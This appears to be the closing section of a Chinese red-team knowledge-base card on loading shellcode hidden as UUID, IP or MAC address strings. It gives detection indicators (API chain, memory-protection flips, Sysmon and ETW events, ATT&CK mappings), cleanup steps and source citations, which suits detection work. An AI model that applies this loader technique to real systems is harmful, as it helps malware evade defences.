- **高熵地址/UUID 文本数组**：`<ENCODED_TXT>` 或脚本文件、命令行中出现大量连续 UUID（`8-4-4-4-12`）、点分 IPv4、冒分 IPv6、MAC 文本行，条数约为 `ceil(len(shellcode)/4..16)`，行间熵由原始载荷决定且常显著高于普通配置文本。文件侧可在 Sysmon 11（FileCreate/FileRead，取决于配置）与内容扫描中观察；若直接把数组嵌入脚本命令行，Sysmon 1（`CommandLine`）与安全日志 4688 可见超长高熵文本。误报面：合法资产清单、测试向量文件与日志中的 UUID/IP 列表，需结合后续 API 与内存行为关联，不能仅凭文本形态定性。
- **地址解析 API 导入或动态解析**：静态导入表可见 `rpcrt4.dll!UuidFromStringA`（`rpcrt4.lib`），动态解析路径可见 `GetModuleHandleW(L"ntdll.dll")` → `GetProcAddress("RtlIpv4StringToAddressA"/"RtlIpv6StringToAddressA")`，以及回退路径的 `inet_pton`/`inet_ntoa`/`inet_ntop`。ETW-TI（`Microsoft-Windows-Threat-Intelligence`）与用户态 API 监控可记录这些调用及调用栈；Sysmon 7（`ImageLoad`）可见 `rpcrt4.dll` 加载。误报面：正常解析地址字符串的网络工具与服务，需与紧随其后的可执行页分配关联。
- **RW 写入 → RX 私有页 → 线程创建**：`VirtualAlloc(MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)` 与 `HeapAlloc` 写入后，出现 `VirtualProtect(..., PAGE_EXECUTE_READ, &old)` 翻转，随后 `CreateThread`。ETW-TI 的 `NtAllocateVirtualMemory`/`NtProtectVirtualMemory` 事件可带基址、长度、`OldProtect`/`NewProtect` 与调用栈（字段随 build 变化，需相应消费权限）；Sysmon 8（`CreateRemoteThread`）在**跨进程变体**中命中，`GrantedAccess` 含 `PROCESS_VM_WRITE`/`PROCESS_VM_OPERATION` 时还会触发 Sysmon 10（`ProcessAccess`）。本卡为本进程线程，通常只见 Sysmon 1（`ProcessCreate`）而**不产生** Sysmon 8，不能把「无 Sysmon 8」判作无行为。对应规则名与阈值**写卡时回填**。
- **ATT&CK 关联**：`T1027.013`（Obfuscated Files or Information: Encrypted/Encoded File，<https://attack.mitre.org/techniques/T1027.013/>，对应地址/UUID 文本编码隐藏可执行字节）与 `T1140`（Deobfuscate/Decode Files or Information，<https://attack.mitre.org/techniques/T1140/>，对应按行解析还原为可执行字节）；执行阶段涉及 `T1620`（Reflective Code Loading，视具体加载形态）。库内无本卡专属 Sigma/Suricata/YARA 规则，规则名与字段落点**写卡时回填**；规则目录见 [Sigma 规则 README](../../../../检测响应/Sigma规则/README.md) 与 [YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)。

## 清理与回滚

- 删除测试产物：删除 `encode_addresses.py` 的 `__pycache__`/`.pyc`、编译得到的 `decode_addresses.exe` 与 `.obj`、测试生成的 `<ENCODED_TXT>`、自备测试 shellcode 文件与临时 `cskf.json`；日志只写 `stderr`，若重定向到文件则一并删除，不提交任何二进制、日志或编码数组入库。
- 还原运行配置：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_LOG_LEVEL`、`CSKF_SHELLCODE_FILE`、`CSKF_ENCODED_TXT`、`CSKF_ENCODE_MODE`、`CSKF_DECODE_MODE`（Bash `unset ...`；PowerShell `Remove-Item Env:CSKF_*`），复验 `Get-ChildItem Env:CSKF_*` 或 `env | grep '^CSKF_'` 无残留。
- 进程与内存回滚：本卡默认在当前进程内创建线程并等待结束，随后 `CloseHandle` 与 `VirtualFree(..., MEM_RELEASE)` 释放可执行私有页，`HeapGuard` 释放 `HeapAlloc` 缓冲；若 `--keep-padding` 或自建线程超时导致页未释放，直接终止自建靶场进程或回滚隔离测试虚拟机快照，不手工改写系统 DLL。
- 复验方法：先运行 `python encode_addresses.py --selftest` 与 `decode_addresses.exe --selftest` 确认退出 0；再用 `decode_addresses.exe --no-exec` 核对解码与填充（不创建线程）；如采集过 ETW/Sysmon 事件，按备份恢复采集配置并停掉自建会话、删除 `.etl`/`.evtx` 副本，复验系统与采集配置和测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头 7 字段、代码单元分段、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-184 需求行与交付约定）。
- [代码卡 README](../README.md)、[协议与帧格式约定](../协议与帧格式约定.md)、[C2流量与协议特征/检测映射.md](../../../C2流量与协议特征/检测映射.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)。本次按写入边界只创建本卡文件，未改 README 与交接清单。

### 官方文档与标准

| 标题 | 发布者 | 原始地址 | 版本/日期 | 许可 |
| --- | --- | --- | --- | --- |
| UuidFromStringA function (rpcdce.h) | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/rpcdce/nf-rpcdce-uuidfromstringa> | Windows SDK 10.0.22621；文档以在线页为准 | 文档 CC BY 4.0 |
| UuidToStringA / RpcStringFreeA functions | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/rpcdce/nf-rpcdce-uuidtostringa> ；<https://learn.microsoft.com/en-us/windows/win32/api/rpcdce/nf-rpcdce-rpcstringfree> | 同上 | 文档 CC BY 4.0 |
| RtlIpv4StringToAddressA / RtlIpv6StringToAddressA | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/ntdll/nf-ntdll-rtlipv4stringtoaddressa> ；<https://learn.microsoft.com/en-us/windows/win32/api/ntdll/nf-ntdll-rtlipv6stringtoaddressa> | Windows Vista 及以上导出；签名以在线页为准 | 文档 CC BY 4.0 |
| Python `uuid` / `socket` 标准库 | Python Software Foundation | <https://docs.python.org/3/library/uuid.html> ；<https://docs.python.org/3/library/socket.html> | Python 3.10+（D02 第 8 节基线 3.11+） | Python Software Foundation License |
| RFC 4122 / RFC 5952 / RFC 3629 / RFC 8259 | IETF | <https://www.rfc-editor.org/rfc/rfc4122> ；<https://www.rfc-editor.org/rfc/rfc5952> ；<https://www.rfc-editor.org/rfc/rfc3629> ；<https://www.rfc-editor.org/rfc/rfc8259> | 分别对应 UUID、IPv6 文本表示、UTF-8、JSON | 各 RFC 许可见原文 |
| MITRE ATT&CK T1027.013、T1140、T1620 | The MITRE Corporation | <https://attack.mitre.org/techniques/T1027/013/> ；<https://attack.mitre.org/techniques/T1140/> ；<https://attack.mitre.org/techniques/T1620/> | 页面版本以官方站点为准 | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本文与所附 Python、C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft API 名称、RFC 编号、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对。`cskf.json` 示例、`cskf.jsonl` 示例、摘要前 8 位与时间戳均为虚构或靶场默认值，不含真实 C2 地址、令牌、凭据、密钥与真实恶意载荷。

取得日期：2026-12-23。
